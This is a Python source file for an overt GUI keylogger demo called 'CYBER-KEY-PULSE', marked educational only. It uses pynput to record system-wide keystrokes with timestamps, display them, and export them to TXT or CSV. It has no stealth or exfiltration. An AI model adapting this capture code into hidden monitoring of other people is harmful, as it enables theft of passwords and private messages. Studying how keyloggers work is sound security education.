import customtkinter as ctk
from tkinter import scrolledtext, filedialog, messagebox
from pynput import keyboard
import csv
from datetime import datetime
import webbrowser

# -------------------- Global Variables --------------------
captured_keys = []
listener = None
filter_option = "All"

# -------------------- Initialize App --------------------
ctk.set_appearance_mode("dark")
ctk.set_default_color_theme("green")

app = ctk.CTk()
app.title("CYBER-KEY-PULSE - Educational Only")
app.geometry("920x540")

# -------------------- Functions --------------------
def start_keylogger():
    global listener
    start_button.configure(state="disabled")
    stop_button.configure(state="normal")

    def on_press(key):
        global captured_keys
        try:
            key_val = key.char
            if filter_option == "Letters" and not key_val.isalpha():
                return
            if filter_option == "Numbers" and not key_val.isdigit():
                return
        except AttributeError:
            key_val = str(key)

        timestamp = datetime.now().strftime("%H:%M:%S")
        captured_keys.append(f"[{timestamp}] {key_val}")
        update_display()

    listener = keyboard.Listener(on_press=on_press)
    listener.start()

def stop_keylogger():
    global listener
    if listener:
        listener.stop()
    start_button.configure(state="normal")
    stop_button.configure(state="disabled")

def update_display():
    display_area.configure(state='normal')
    display_area.delete(1.0, ctk.END)
    for line in captured_keys:
        display_area.insert(ctk.END, line + "\n")
    display_area.configure(state='disabled')
    display_area.see(ctk.END)

def clear_keys():
    global captured_keys
    captured_keys = []
    update_display()

def save_file():
    if not captured_keys:
        messagebox.showwarning("Warning", "No keys captured to save!")
        return
    file_path = filedialog.asksaveasfilename(defaultextension=".txt",
                                             filetypes=[("Text Files", "*.txt")])
    if file_path:
        with open(file_path, "w") as f:
            f.write("\n".join(captured_keys))
        messagebox.showinfo("Saved", f"Captured keys saved to {file_path}")

def export_csv():
    if not captured_keys:
        messagebox.showwarning("Warning", "No keys captured to export!")
        return
    file_path = filedialog.asksaveasfilename(defaultextension=".csv",
                                             filetypes=[("CSV Files", "*.csv")])
    if file_path:
        with open(file_path, "w", newline='') as csvfile:
            writer = csv.writer(csvfile)
            writer.writerow(["Timestamp", "Key"])
            for line in captured_keys:
                ts, key_val = line.split('] ', 1)
                writer.writerow([ts[1:], key_val])
        messagebox.showinfo("Exported", f"Captured keys exported to {file_path}")

def set_filter():
    global filter_option
    filter_option = filter_var.get()

def open_link(url):
    webbrowser.open(url)

# -------------------- GUI Setup --------------------
# Title
ctk.CTkLabel(app, text="CYBER-KEY-PULSE", font=("Helvetica", 20, "bold")).pack(pady=5)

# Main frame
main_frame = ctk.CTkFrame(app)
main_frame.pack(fill=ctk.BOTH, expand=True, padx=10, pady=5)

# Left Frame: Buttons & Filters
left_frame = ctk.CTkFrame(main_frame)
left_frame.pack(side=ctk.LEFT, fill=ctk.Y, padx=5)

start_button = ctk.CTkButton(left_frame, text="Start Keylogger", command=start_keylogger)
start_button.pack(pady=5)
stop_button = ctk.CTkButton(left_frame, text="Stop Keylogger", command=stop_keylogger, state="disabled")
stop_button.pack(pady=5)
clear_button = ctk.CTkButton(left_frame, text="Clear Keys", command=clear_keys)
clear_button.pack(pady=5)
save_button = ctk.CTkButton(left_frame, text="Save TXT", command=save_file)
save_button.pack(pady=5)
export_button = ctk.CTkButton(left_frame, text="Export CSV", command=export_csv)
export_button.pack(pady=5)

# Filter options
filter_var = ctk.StringVar(value="All")
ctk.CTkLabel(left_frame, text="Filter:").pack(pady=5)
ctk.CTkRadioButton(left_frame, text="All", variable=filter_var, value="All", command=set_filter).pack(anchor="w")
ctk.CTkRadioButton(left_frame, text="Letters", variable=filter_var, value="Letters", command=set_filter).pack(anchor="w")
ctk.CTkRadioButton(left_frame, text="Numbers", variable=filter_var, value="Numbers", command=set_filter).pack(anchor="w")

# Center Frame: Captured Keys Display
center_frame = ctk.CTkFrame(main_frame)
center_frame.pack(side=ctk.LEFT, fill=ctk.BOTH, expand=True, padx=5)
display_area = scrolledtext.ScrolledText(center_frame, width=60, height=25, state="disabled", wrap=ctk.WORD)
display_area.pack(fill=ctk.BOTH, expand=True)

# Right Frame: Educational Notes + Personal Info
right_frame = ctk.CTkFrame(main_frame, corner_radius=15, fg_color="#222222")
right_frame.pack(side=ctk.LEFT, fill=ctk.Y, padx=5, pady=10)

# Educational Notes
ctk.CTkLabel(right_frame, text="Educational Notes", font=("Helvetica", 12, "bold")).pack(pady=(10,5))
notes = """- Capture only on your machine
- Do not use on others
- Learn keylogger prevention:
  1. Strong passwords
  2. Update software
  3. Avoid suspicious downloads"""
ctk.CTkLabel(right_frame, text=notes, justify="left", wraplength=170, font=("Helvetica", 10)).pack(padx=5, pady=5)

# Personal Info Card
ctk.CTkLabel(right_frame, text="Created by: Y Rajkumar", font=("Helvetica", 11, "bold")).pack(pady=(10,2))
ctk.CTkButton(right_frame, text="LinkedIn", command=lambda: open_link("https://www.linkedin.com/in/yarra-raj-kumar-363833297/")).pack(pady=2, padx=10, fill="x")
ctk.CTkButton(right_frame, text="GitHub", command=lambda: open_link("https://github.com/RajJJDVPD")).pack(pady=2, padx=10, fill="x")
ctk.CTkLabel(right_frame, text="Email: rajkumar0yarra@gmail.com", font=("Helvetica", 10), wraplength=170).pack(pady=2)

# Footer Disclaimer
ctk.CTkLabel(app, text="© 2025 Y Rajkumar | Educational Use Only", font=("Helvetica", 10)).pack(pady=5)

# -------------------- Run App --------------------
app.mainloop()
